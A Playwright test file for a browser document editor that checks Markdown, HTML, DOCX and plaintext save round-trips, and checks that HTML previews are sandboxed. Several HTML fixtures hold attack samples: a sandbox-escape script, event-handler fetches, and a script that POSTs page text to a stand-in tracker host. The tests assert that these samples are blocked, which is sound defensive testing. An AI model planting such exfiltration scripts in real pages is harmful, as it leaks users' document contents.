// SPDX-License-Identifier: Apache-2.0
import { test, expect } from '@playwright/test'

test.beforeEach(async ({ page }) => {
  await page.goto('/harness.html')
  await page.waitForFunction(() => 'harness' in window)
})

test('Markdown retains source bytes and edits reopen without a picker', async ({ page }) => {
  const source =
    '\uFEFF---\r\ntitle: Browser roundtrip\r\n---\r\n\r\n# Keep this heading\r\n\r\nOriginal **bold** text.\r\n'
  await page.evaluate((text) => window.harness.open('markdown', text), source)
  const editor = page.locator('.tiptap').first()
  await expect(editor).toContainText('Keep this heading')
  expect((await page.evaluate(() => window.harness.save())).text).toBe(source)
  await editor.click()
  await page.keyboard.press('ControlOrMeta+End')
  await page.keyboard.type(' Browser edit')
  const saved = await page.evaluate(() => window.harness.save())
  expect(saved.text).toContain('Browser edit')
  expect(saved.text).toMatch(/^\uFEFF---\r\n/)
  await page.evaluate((bytes) => window.harness.open('markdown', undefined, bytes), saved.bytes)
  await expect(page.locator('.tiptap').first()).toContainText('Browser edit')
  expect(await page.evaluate(() => window.harness.calls)).toEqual({ save: 0, open: 0 })
})

test('HTML source and sandboxed preview survive edit and reopen', async ({ page }) => {
  const source =
    '<!DOCTYPE html>\r\n<html><head><title>Example</title></head><body><h1>Browser HTML</h1><script>parent.document.body.dataset.escape="bad"</script></body></html>\r\n'
  await page.evaluate((text) => window.harness.open('html', text), source)
  await expect(page.locator('.cm-content')).toContainText('Browser HTML')
  expect((await page.evaluate(() => window.harness.save())).text).toBe(source)
  await expect(page.frameLocator('.preview-frame').locator('h1')).toHaveText('Browser HTML')
  expect(await page.evaluate(() => document.body.dataset.escape)).toBeUndefined()
  await page.getByRole('tab', { name: 'Source', exact: true }).click()
  await page.locator('.cm-content').click()
  await page.keyboard.press('ControlOrMeta+End')
  await page.keyboard.type('\n<!-- Browser edit -->')
  const saved = await page.evaluate(() => window.harness.save())
  expect(saved.text).toContain('Browser edit')
  await page.evaluate((bytes) => window.harness.open('html', undefined, bytes), saved.bytes)
  await expect(page.locator('.cm-content')).toContainText('Browser edit')
  expect(await page.evaluate(() => window.harness.calls)).toEqual({ save: 0, open: 0 })
})

test('DOCX clean bytes are exact and edited output reopens in the actual word processor', async ({
  page,
}) => {
  const source = await page.evaluate(() => window.harness.blankDocx())
  await page.evaluate((bytes) => window.harness.open('docs', undefined, bytes), source)
  const editor = page.locator('.tiptap').first()
  await expect(editor).toBeVisible()
  expect((await page.evaluate(() => window.harness.save())).bytes).toEqual(source)
  await editor.click()
  await page.keyboard.type('Browser DOCX roundtrip')
  const saved = await page.evaluate(() => window.harness.save())
  expect(await page.evaluate((bytes) => window.harness.readDocx(bytes), saved.bytes)).toContain(
    'Browser DOCX roundtrip',
  )
  await page.evaluate((bytes) => window.harness.open('docs', undefined, bytes), saved.bytes)
  await expect(page.locator('.tiptap').first()).toContainText('Browser DOCX roundtrip')
  expect(await page.evaluate(() => window.harness.calls)).toEqual({ save: 0, open: 0 })
})

test('upstream kitchen-sink DOCX fixture retains untouched ZIP parts after a browser edit', async ({
  page,
}) => {
  const source = await page.evaluate(() => window.harness.fixtureDocx())
  await page.evaluate((bytes) => window.harness.open('docs', undefined, bytes), source)
  const editor = page.locator('.tiptap').first()
  await expect(editor).toContainText('尾段。')
  expect((await page.evaluate(() => window.harness.save())).bytes).toEqual(source)
  await editor.locator('p').first().click()
  await page.keyboard.press('Home')
  await page.keyboard.type('Browser fixture edit. ')
  const saved = await page.evaluate(() => window.harness.save())
  const before = await page.evaluate((bytes) => window.harness.zipEntries(bytes), source)
  const after = await page.evaluate((bytes) => window.harness.zipEntries(bytes), saved.bytes)
  expect(Object.keys(after).sort()).toEqual(Object.keys(before).sort())
  for (const [name, bytes] of Object.entries(before)) {
    if (name !== 'word/document.xml') expect(after[name], name).toEqual(bytes)
  }
  expect(await page.evaluate((bytes) => window.harness.readDocx(bytes), saved.bytes)).toContain(
    'Browser fixture edit.',
  )
})

test('HTML blocks tracker images, authored fetch and event handlers while its trusted inspector works', async ({
  page,
}) => {
  const requests: string[] = []
  await page.route('https://gladoffice-tracker.invalid/**', (route) => {
    requests.push(route.request().url())
    return route.abort()
  })
  // Match the production parent's script policy after Vite's test-only bootstrap has run.
  await page.evaluate(() => {
    const policy = document.createElement('meta')
    policy.httpEquiv = 'Content-Security-Policy'
    policy.content =
      "script-src 'self' 'wasm-unsafe-eval'; connect-src 'self' https:; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: https:"
    document.head.append(policy)
  })
  const source =
    '<!doctype html><html><head><meta http-equiv="refresh" content="0;url=https://gladoffice-tracker.invalid/refresh"><style>body{background-image:url(https://gladoffice-tracker.invalid/css)}</style></head><body><h1 onclick="fetch(\'https://gladoffice-tracker.invalid/event\')">Offline heading</h1><img src="https://gladoffice-tracker.invalid/pixel" onerror="fetch(\'https://gladoffice-tracker.invalid/error\')"><script nonce="attacker">fetch("https://gladoffice-tracker.invalid/fetch",{method:"POST",body:document.body.innerText})</script><a href="https://gladoffice-tracker.invalid/link">Tracking link</a></body></html>'
  await page.evaluate((text) => window.harness.open('html', text), source)
  const preview = page.frameLocator('.preview-frame')
  await expect(preview.locator('h1')).toHaveText('Offline heading')
  await expect(preview.locator('style[data-gx-inspector]')).toHaveCount(1)
  expect((await page.evaluate(() => window.harness.save())).text).toBe(source)
  await preview.locator('h1').dblclick()
  await expect(preview.locator('h1')).toHaveAttribute('contenteditable', 'plaintext-only')
  await preview.locator('h1').press('End')
  await preview.locator('h1').pressSequentially(' edited locally')
  await preview.locator('h1').press('Escape')
  await page.getByRole('tab', { name: 'Source', exact: true }).click()
  await expect(page.locator('.cm-content')).toContainText('edited locally')
  expect((await page.evaluate(() => window.harness.save())).text).toContain('edited locally')
  expect(requests).toEqual([])
})

test('Markdown remote images use local placeholders without rewriting saved URLs', async ({
  page,
}) => {
  const requests: string[] = []
  await page.route('https://gladoffice-tracker.invalid/**', (route) => {
    requests.push(route.request().url())
    return route.abort()
  })
  const source =
    '# Private note\n\n![tracker](https://gladoffice-tracker.invalid/pixel?secret=fixture)\n'
  await page.evaluate((text) => window.harness.open('markdown', text), source)
  const image = page.locator('.tiptap img[data-gladoffice-blocked-remote]')
  await expect(image).toHaveCount(1)
  await expect(image).toHaveAttribute('src', /^data:image\/svg\+xml,/)
  expect((await page.evaluate(() => window.harness.save())).text).toBe(source)
  expect(requests).toEqual([])
})

test('browser WaveDrom rendering is passive and does not require unsafe eval', async ({ page }) => {
  const requests: string[] = []
  await page.route('https://gladoffice-tracker.invalid/**', (route) => {
    requests.push(route.request().url())
    return route.abort()
  })
  await page.evaluate(() => {
    const policy = document.createElement('meta')
    policy.httpEquiv = 'Content-Security-Policy'
    policy.content =
      "script-src 'self' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: https:"
    document.head.append(policy)
  })
  const source =
    '```wavedrom\n{ signal: [{ name: ["image", {href: "https://gladoffice-tracker.invalid/diagram"}], wave: "p..." }] }\n```\n'
  await page.evaluate((text) => window.harness.open('markdown', text), source)
  await expect(page.locator('.md-diagram-preview img')).toBeVisible()
  await expect(page.locator('.md-diagram-preview svg')).toHaveCount(0)
  expect((await page.evaluate(() => window.harness.save())).text).toBe(source)
  expect(requests).toEqual([])
})

test('shell theme and completed saves do not reset Markdown content or suppress later dirty edits', async ({
  page,
}) => {
  await page.evaluate(() => window.harness.open('markdown', '# Theme check\n\nEditable text.\n'))
  const paragraph = page.locator('.tiptap p').first()
  await paragraph.click()
  await page.keyboard.press('End')
  await page.keyboard.type(' First edit')
  const first = await page.evaluate(() => window.harness.save())
  await page.evaluate((bytes) => {
    window.dispatchEvent(
      new CustomEvent('gladoffice-save-complete', {
        detail: {
          clean: true,
          file: {
            id: 'browser-contract-file',
            name: 'Renamed.md',
            bytes: new Uint8Array(bytes),
            mimeType: 'text/markdown',
            lastModified: 100,
          },
        },
      }),
    )
    document.body.tabIndex = -1
    document.body.focus()
    window.dispatchEvent(new CustomEvent('gladoffice-theme-changed', { detail: { theme: 'dark' } }))
  }, first.bytes)
  await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark')
  await paragraph.click()
  await page.keyboard.press('End')
  await page.keyboard.type(' Second edit')
  const saved = await page.evaluate(() => window.harness.save())
  expect(saved.text).toContain('First edit Second edit')
  expect(await page.evaluate(() => window.harness.dirty.at(-1))).toBe(true)
})

test('plaintext files serialize the visible source editor without Markdown conversion', async ({
  page,
}) => {
  const source = '\uFEFFLine one.\r\nKeep *literal* characters and spacing.\r\n'
  await page.evaluate(
    (text) => window.harness.open('markdown', text, undefined, 'Notes.txt'),
    source,
  )
  // A shell save can arrive before the source editor's first paint.
  expect((await page.evaluate(() => window.harness.save())).text).toBe(source)
  const editor = page.locator('.cm-content')
  await expect(editor).toContainText('Keep *literal* characters')
  await editor.click()
  await page.keyboard.press('ControlOrMeta+End')
  await page.keyboard.type('Additional text.')
  const saved = await page.evaluate(() => window.harness.save())
  expect(saved.text).toContain('Keep *literal* characters and spacing.\r\nAdditional text.')
  expect(saved.text.startsWith('\uFEFF')).toBe(true)
  expect(saved.mimeType).toBe('text/plain')
  await page.evaluate(
    (bytes) => window.harness.open('markdown', undefined, bytes, 'Notes.txt'),
    saved.bytes,
  )
  await expect(page.locator('.cm-content')).toContainText('Additional text.')
  expect((await page.evaluate(() => window.harness.save())).bytes).toEqual(saved.bytes)
})

declare global {
  interface Window {
    harness: {
      open(
        kind: 'docs' | 'markdown' | 'html',
        text?: string,
        bytes?: number[],
        name?: string,
      ): Promise<void>
      save(): Promise<{ bytes: number[]; text: string; mimeType: string }>
      blankDocx(): Promise<number[]>
      fixtureDocx(): Promise<number[]>
      zipEntries(bytes: number[]): Promise<Record<string, number[]>>
      readDocx(bytes: number[]): Promise<string>
      calls: { save: number; open: number }
      dirty: boolean[]
    }
  }
}
